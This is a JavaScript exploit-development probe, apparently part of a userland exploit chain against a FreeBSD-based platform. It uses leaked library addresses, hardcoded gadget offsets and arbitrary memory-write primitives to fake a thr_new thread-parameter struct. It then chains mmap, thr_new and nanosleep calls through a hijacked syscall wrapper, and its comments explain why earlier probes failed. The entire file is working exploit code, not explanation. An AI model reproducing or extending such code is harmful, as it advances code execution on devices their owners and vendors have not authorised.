// thr_new with the real FreeBSD sizeof(struct thr_param) = 0x68.
// Previous probes passed 0x80 (> sizeof), which sys_thr_new rejects with EINVAL
// before reading the struct. The new thread writes its TID to child_tid and
// parent_tid before TLS setup, so a nonzero ptid proves creation even if the
// thread dies immediately.
function poc_run() {
  const base = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const stack = 0x300000000;
  const param = malloc(0x68);
  const ctid = malloc(8);
  const ptid = malloc(8);
  const tls = malloc(0x1000);
  const ts = malloc(0x10);

  for (let i = 0; i < 0x68; i++) write8(param + i, 0);
  write64(param + 0x00, base + 0x1b6d0); // thr_exit stub: never returns
  write64(param + 0x08, 0);              // arg
  write64(param + 0x10, stack);          // stack_base
  write64(param + 0x18, 0x4000);         // stack_size
  write64(param + 0x20, tls);            // tls_base
  write64(param + 0x28, 0);              // tls_size
  write64(param + 0x30, ctid);           // child_tid
  write64(param + 0x38, ptid);           // parent_tid
  write32(param + 0x40, 0);              // flags
  write64(param + 0x48, 0);              // rtp

  write64(ts, 0);
  write64(ts + 8, 50000000); // 50 ms

  globalThis.PROBE_OUTPUTS = [
    { tag: 'ctid', addr: ctid, length: 8 },
    { tag: 'ptid', addr: ptid, length: 8 },
    { tag: 'param_head', addr: param, length: 0x50 },
  ];

  return [
    {
      rax: SYSCALL.mmap,
      address: native_context.targets.syscall_wrapper,
      args: [stack, 0x8000, PROT_READ | PROT_WRITE, 0x1012, -1, 0],
      tag: 'mmap_thread_stack',
    },
    { address: base + 0x1d470, args: [param, 0x68], tag: 'thr_new_0x68' },
    { rax: SYSCALL.nanosleep, address: native_context.targets.syscall_wrapper, args: [ts, 0], tag: 'nanosleep_50ms' },
    { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
  ];
}
